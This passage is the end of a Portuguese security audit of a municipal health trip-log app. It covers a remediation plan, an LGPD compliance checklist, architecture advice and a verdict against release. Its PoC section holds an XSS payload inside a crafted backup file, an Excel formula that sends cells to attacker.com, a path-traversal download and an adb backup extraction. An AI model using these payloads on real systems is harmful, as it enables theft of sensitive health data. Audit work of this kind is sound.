| P0 | Sanitizar relatórios (DOMPurify + Excel escape) | 4h | Frontend |
| P0 | Validar MIME type + filename no Web Share | 3h | Frontend |
| P0 | Desabilitar `android:allowBackup` + backup_rules | 1h | Android |
| P1 | Hardening Zod schema (tamanhos, regex, base64) | 3h | Backend |
| P1 | Criptografar backup exportado | 4h | Backend |

### FASE 2 — LGPD COMPLIANCE (MÉDIO) — **ATÉ 30 DIAS**
| Prioridade | Task | Esforço |
|------------|------|---------|
| P2 | Headers de segurança (X-Frame-Options, Referrer-Policy, Permissions-Policy) | 2h |
| P2 | Network Security Config Android | 1h |
| P2 | Consentimento LGPD granular + registro | 8h |
| P2 | Portal do titular (acesso, retificação, eliminação, portabilidade) | 16h |
| P2 | Auditoria de logs de acesso a dados sensíveis | 4h |

### FASE 3 — HARDENING CONTÍNUO (BAIXO) — **SPRINT SEGUINTE**
| Prioridade | Task | Esforço |
|------------|------|---------|
| P3 | Code review `PhotoGalleryWithViewer` | 1h |
| P3 | Testes de penetração (OWASP MASVS) | 16h |
| P3 | Bug bounty / VDP | Contínuo |

---

## 11. EVIDÊNCIAS DE TESTE (PoC CONCEITUAIS)

### PoC 1: XSS via Backup Import → Relatório
```bash
# 1. Criar backup malicioso
cat > malicious_backup.json << 'EOF'
{
  "version": 3,
  "exportedAt": "2026-12-02T10:00:00.000Z",
  "settings": {"originCity":"Barra Velha","enablePatientAndPurpose":true,"includePatientInReport":true,"googleDriveFolderUrl":"","whatsappNumber":"","destinationEmail":""},
  "drivers": [], "vehicles": [], "cities": [], "institutions": [],
  "trips": [{
    "id": "trip_xss",
    "departureDate": "01/12/2026",
    "departureTime": "08:00",
    "driverId": "d1", "driverName": "Teste",
    "vehicleId": "v1", "vehiclePlate": "ABC-1234", "vehicleModel": "Teste",
    "initialKm": 1000, "initialFuel": "Cheio", "originCity": "Barra Velha",
    "damageCheck": {"hasDamage": false, "description": "", "photos": []},
    "stops": [{"id":"s1","cityId":"city_bv","cityName":"Barra Velha","institutionId":"inst_bv_1","institutionName":"PA 24h"}],
    "patientAttendance": {"attended": true, "description": "", "photos": []},
    "extraServices": {"hasExtraService": false, "description": ""},
    "returnTime": "12:00",
    "finalKm": 1050, "finalFuel": "1/2", "notes": "<img src=x onerror=alert('XSS-via-backup')>",
    "patient": "Paciente Teste", "purpose": "Consulta",
    "version": "v2", "createdAt": 1701500000000, "updatedAt": 1701500000000
  }],
  "overtime": []
}
EOF

# 2. Importar no app → gerar relatório texto → abrir blob
# Resultado: alert('XSS-via-backup') executa no contexto do app
```

### PoC 2: Formula Injection Excel
```typescript
// Em TripForm, campo "Observações":
"=HYPERLINK(\"http://attacker.com/steal?\"&A1:A100)"

// Exportar Excel → abrir no Excel/Google Sheets → fórmula executa
// Exfiltra dados da planilha para servidor atacante
```

### PoC 3: Path Traversal Download
```typescript
// Console do navegador (ou backup corrompido):
downloadBlob(new Blob(['malware']), '../../evil.exe');
// Baixa arquivo como 'evil.exe' na pasta do usuário (Desktop/Downloads)
```

### PoC 4: FileProvider Access (Android)
```bash
# Com app instalado e allowBackup=true
adb backup -f backup.ab com.barrassaude.diario
# Extrai backup.ab → acesso a TODOS os arquivos do sandbox incluindo IndexedDB (via WebView data)
```

---

## 12. CHECKLIST LGPD — AÇÕES OBRIGATÓRIAS

| # | Ação | Art. LGPD | Prazo | Status |
|---|------|-----------|-------|--------|
| 1 | Implementar criptografia AES-GCM para dados sensíveis (paciente, finalidade, fotos) | 11, 46 | Imediato | ❌ |
| 2 | Criar termo de consentimento granular (finalidade, compartilhamento, retenção) | 7, 8 | Imediato | ❌ |
| 3 | Implementar portal do titular (acesso, retificação, eliminação, portabilidade) | 16-20 | 30 dias | ❌ |
| 4 | Registrar consentimento (timestamp, versão, IP/hash dispositivo) | 7, 8 | Imediato | ❌ |
| 5 | Política de privacidade acessível no app | 9 | Imediato | ❌ |
| 6 | Definir e implementar retenção/exclusão automática | 15, 16 | 30 dias | ❌ |
| 7 | Plano de resposta a incidentes + notificação ANPD | 48 | 15 dias | ❌ |
| 8 | DPIA (Relatório de Impacto à Proteção de Dados) — obrigatório para dados de saúde | 38 | 30 dias | ❌ |
| 9 | Treinamento da equipe em LGPD | 41 | Contínuo | ❌ |
| 10 | Nomear Encarregado (DPO) | 41 | Imediato | ❌ |

---

## 13. RECOMENDAÇÕES ARQUITETURAIS

1. **Separar dados sensíveis em store criptografado** — não misturar com dados operacionais
2. **Implementar chave derivada de biometria/PIN** (WebAuthn / Credential Management) — não senha hardcoded
3. **Adicionar audit log imutável** (append-only) para acessos a dados de paciente
4. **Considerar backend mínimo** para sincronização criptografada + revogação remota
5. **Testes de segurança automatizados** no CI (OWASP ZAP, dependency-check, secret scanning)

---

## 14. CONCLUSÃO

O app **Diário de Bordo Saúde Barra Velha v6** apresenta **superfície de ataque moderada-alta** para um aplicativo que processa **dados sensíveis de saúde (LGPD Art. 11)**. 

**Três vulnerabilidades CRÍTICAS** (CSP ausente, cleartext storage, FileProvider excessivo) **bloqueiam release em produção** até mitigação. 

**Compliance LGPD está em ~35%** — gaps graves em criptografia, consentimento, direitos do titular e plano de incidente.

**Recomendação:** **NÃO RELEASEAR EM PRODUÇÃO** sem completar Fase 1 (7 tasks, ~25h). Fase 2 (LGPD) deve ser concluída em 30 dias para evitar sanções ANPD.

---

**Fim do Relatório**  
**Assinatura:** Especialista em Segurança — Equipe Vox Dutra  
**Data:** 2026-12-02  
**Classificação:** CONFIDENCIAL